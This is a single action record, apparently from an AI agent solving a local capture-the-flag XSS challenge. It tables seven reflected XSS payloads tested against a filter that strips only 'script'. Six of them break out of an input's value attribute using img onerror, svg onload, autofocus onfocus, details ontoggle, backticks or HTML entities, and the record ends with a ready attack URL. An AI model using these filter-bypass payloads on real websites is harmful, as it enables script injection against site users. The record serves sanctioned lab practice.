# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 7个payload全部回显成功，多个构成有效注入，记录证据后收口

## Params

```json
{"@action":"output_evidence","evidence":"## 绕过Payload回显验证结果\n\n向 `http://127.0.0.1:32836/page?name=` 发送7个绕过payload，全部返回200 OK，回显分析如下：\n\n| # | Payload | 回显 | 有效性 |\n|---|---------|------|--------|\n| 1 | `\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e` | `value=\"\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e\"\u003e` | 有效：跳出value属性，img+onerror作为独立HTML标签注入 |\n| 2 | `\"\u003e\u003csvg onload=alert('XSS')\u003e` | `value=\"\"\u003e\u003csvg onload=alert('XSS')\u003e\"\u003e` | 有效：同上 |\n| 3 | `\"\u003e\u003cinput autofocus onfocus=alert('XSS')\u003e` | `value=\"\"\u003e\u003cinput autofocus onfocus=alert('XSS')\u003e\"\u003e` | 有效：autofocus自动触发onfocus |\n| 4 | `\"\u003e\u003cdetails open ontoggle=alert('XSS')\u003e` | `value=\"\"\u003e\u003cdetails open ontoggle=alert('XSS')\u003e\"\u003e` | 有效：open属性自动触发ontoggle |\n| 5 | `\"\u003e\u003csvg onload=alert\\`XSS\\`\u003e` | `value=\"\"\u003e\u003csvg onload=alert\\`XSS\\`\u003e\"\u003e` | 有效：反引号替代引号 |\n| 6 | `\"\u003e\u003cimg src=x onerror=\u0026#97;...\u0026#41;\u003e` | 完整回显HTML实体 | 有效：浏览器会解码属性中的HTML实体 |\n| 7 | `\"\u003e\u003cscr\u003cscript\u003eipt\u003ealert('XSS')...` | `value=\"\"\u003e\u003cscr\u003c\u003eipt\u003ealert('XSS')...` | 无效：内部script被移除后结构破坏 |\n\n**关键结论**：\n- 过滤规则确认为仅移除`script`子串，所有事件属性向量均不受影响\n- Payload 1-6均构成有效反射型XSS注入（跳出value属性+可执行事件处理器+包含大写XSS）\n- 响应体仍显示\"Failed! Try again!\"，这是游戏关卡逻辑，XSS是否真正执行需浏览器验证\n- 最优候选payload：`\"\u003e\u003csvg onload=alert('XSS')\u003e` 或 `\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e`\n\n**攻击URL**：`http://127.0.0.1:32836/page?name=\"\u003e\u003csvg onload=alert('XSS')\u003e`","human_readable_thought":"7个payload全部回显成功，多个构成有效注入，记录证据后收口","identifier":"evidence_bypass_payload_valid","next_movements":[{"id":"test_bypass_payloads","op":"done"}]}
```

